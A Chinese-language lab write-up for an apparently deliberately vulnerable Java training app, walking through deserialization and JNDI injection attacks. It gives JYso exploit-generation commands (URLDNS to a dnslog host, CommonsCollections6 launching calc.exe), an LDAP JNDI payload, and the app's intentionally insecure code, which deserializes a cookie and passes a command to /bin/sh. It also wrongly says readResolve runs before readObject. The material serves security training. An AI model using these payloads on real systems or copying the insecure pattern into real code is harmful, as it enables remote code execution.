# 简介

Java反序列化漏洞是指攻击者利用Java中的反序列化功能，通过构造特定的序列化数据来实现远程代码执行等攻击。Java中的反序列化功能可以将二进制数据转换成Java对象，反序列化通常用于数据持久化、网络传输等场景。然而，如果攻击者可以控制反序列化的数据，就有可能通过构造恶意的序列化数据，来实现任意的代码执行。
Java反序列化漏洞通常存在于需要从网络或其他不受信任的来源接收对象的应用程序中，比如RMI、JMX、JMS、HTTP、SOAP等。攻击者可以通过发送构造的恶意序列化数据到目标应用程序，来实现远程代码执行等攻击。

# 攻略

## 1）动态反序列化对象

> 考察：从探测依赖到反序列化

### 简单尝试

在页面输入whoami直接序列号EXP，这里的用的依赖的`commons-collections-3.2.1`，通过利用链关键类`ChainedTransformer`进行命令执行。

![image-20240730155132842](https://github.com/en0th/ElectricRat/blob/master/pic/image-20240730155132842.png)

### 工具测试

下载利用工具，https://github.com/qi4L/JYso

通过命令`java -jar JYso-1.3.2.jar -y -g URLDNS -p "all:xxx.dnslog.cn" -f evil.txt`

使用Yakit工具的标签导入文件并进行Base64编码：`{{base64enc({{file()}})}}`

![image-20240730155552696](https://github.com/en0th/ElectricRat/blob/master/pic/image-20240730155552696.png)

发送请求之后看到返回很多关键字，其中`cc31or321`对应利用链`CommonsCollections1、3、5、6、7`

![image-20240730155521069](https://github.com/en0th/ElectricRat/blob/master/pic/image-20240730155521069.png)

尝试多次后使用`CommonsCollections6 `作为利用链，成功触发计算器。

`java -jar JYso-1.3.2.jar -y -g CommonsCollections6 -p calc.exe -f evil.txt`

![image-20240730155933987](https://github.com/en0th/ElectricRat/blob/master/pic/image-20240730155933987.png)

### 2）JNDI注入

> 考察：远程JNDI注入执行利用方式

启动工具：`java -jar JYso-1.3.2.jar -j -i 127.0.0.1 -rP 20001 -lP 20002 -hP 20003`

参考payload：`ldap://127.0.0.1:20002/Deserialization/CommonsCollections6/command/Base64/Y2FsYy5leGU=`

其中`Y2FsYy5leGU=`明文为：`calc.exe`

![image-20240730171201279](https://github.com/en0th/ElectricRat/blob/master/pic/image-20240730171201279.png)

# 开发思路

Java反序列化过程中，涉及到的主要生命周期函数包括：

1. readObject()：在对象反序列化时，这个函数用于读取对象中的数据，并初始化对象的各个成员变量。
2. writeObject()：在对象序列化时，这个函数用于将对象中的数据写入输出流中。
3. readResolve()：在对象反序列化时，这个函数用于处理对象的唯一性，防止反序列化得到不同的对象。
4. writeReplace()：在对象序列化时，这个函数用于处理对象的替换，可以将一个对象替换成另一个对象。

其中，readObject()是最常用的反序列化生命周期函数，也是Java反序列化漏洞的重点关注对象。攻击者通过构造恶意的序列化数据，在readObject()函数中执行任意代码，从而实现远程代码执行攻击。

> readResolve()函数在readObject()函数执行前执行，开发者可以通过对readResolve()函数进行过滤和验证，来增强程序的安全性。

Java反序列化的函数主要包括以下几种：

1. ObjectInputStream.readObject()：从ObjectInputStream中读取对象并进行反序列化。
2. ObjectOutputStream.writeObject()：将对象写入ObjectOutputStream并进行序列化。
3. XMLDecoder.readObject()：从XMLDecoder中读取XML并进行反序列化。
4. XMLEncoder.writeObject()：将对象写入XMLEncoder并进行序列化。
5. JSONDeserializer.deserialize()：从JSON字符串中反序列化对象。
6. Jackson ObjectMapper.readValue()：使用Jackson库从JSON字符串中反序列化对象。

在实现过程中，我直接使用`ObjectInputStream`完成该项演示。对象序列化字符串通过 Cookie 里面的 rememberMe 参数获取。再通过 readObject 实例化对象。
代码来源：`com/pika/electricrat/serialize/SerializeServlet.java`

```
public void serializeView(HttpServletRequest request, HttpServletResponse response){
    response.setContentType("text/plan;charset=utf-8");
    try {
        Cookie hasCookie = checkCookie(request);
        if (hasCookie != null){
            if (hasCookie.getValue().equals("deleteMe")){
                response.getWriter().append("请更新 Cookie rememberMe 并进行请求。");
                return;
            }
            byte[] decode = Base64.getDecoder().decode(hasCookie.getValue());

            ByteArrayInputStream bytes = new ByteArrayInputStream(decode);
            ObjectInputStream in = new ObjectInputStream(bytes);
            Object o = in.readObject();
            response.getWriter().append(((UserSerializeEntity)o).getRes());
            in.close();
        } else {
            response.getWriter().append("请携带 Cookie rememberMe 进行请求。");
        }
    } catch (Exception e){
        e.printStackTrace();
        response.setStatus(500);
    }
}
```

为了达到 RCE 的效果，我先创建了一个类实现`Serializable`。
代码来源：`com/pika/electricrat/serialize/po/UserSerializeEntity.java`

```
public class UserSerializeEntity extends UserEntity implements Serializable {
    private String cmd;
    private String res;

    public String getCmd() {
        return cmd;
    }

    public void setCmd(String cmd) {
        this.cmd = cmd;
    }

    public String getRes() {
        return res;
    }

    public void setRes(String res) {
        this.res = res;
    }

    @Serial
    private void readObject(java.io.ObjectInputStream stream) throws Exception{
        stream.defaultReadObject();
        res = RceServlet.execCmd(cmd);
    }
}
```

重写 readObject 让它在实例化的时候执行`RceServlet.execCmd`函数，这个函数是我自己编写用来执行命令的函数。这里图方便直接引用了。实际上应该自己写`Runtime.getRuntime().exec`，下面是`execCmd`方法的详细。
代码来源：`com/pika/electricrat/rce/RceServlet.java`

```
public static String execCmd(String cmd) throws IOException, InterruptedException {
    List<String> bash_cmd = new ArrayList<>();
    bash_cmd.add("/bin/sh");
    bash_cmd.add("-c");
    bash_cmd.add(cmd);
    Process p = Runtime.getRuntime().exec(bash_cmd.toArray(new String[bash_cmd.size()]));
    InputStream is = p.getInputStream();
    BufferedReader reader = new BufferedReader(new InputStreamReader(is, StandardCharsets.UTF_8));
    String line;
    StringBuilder text = new StringBuilder();
    while((line = reader.readLine())!= null){
        text.append(line).append("\n");
    }
    p.waitFor();
    is.close();
    reader.close();
    p.destroy();
    return text.toString();
}
```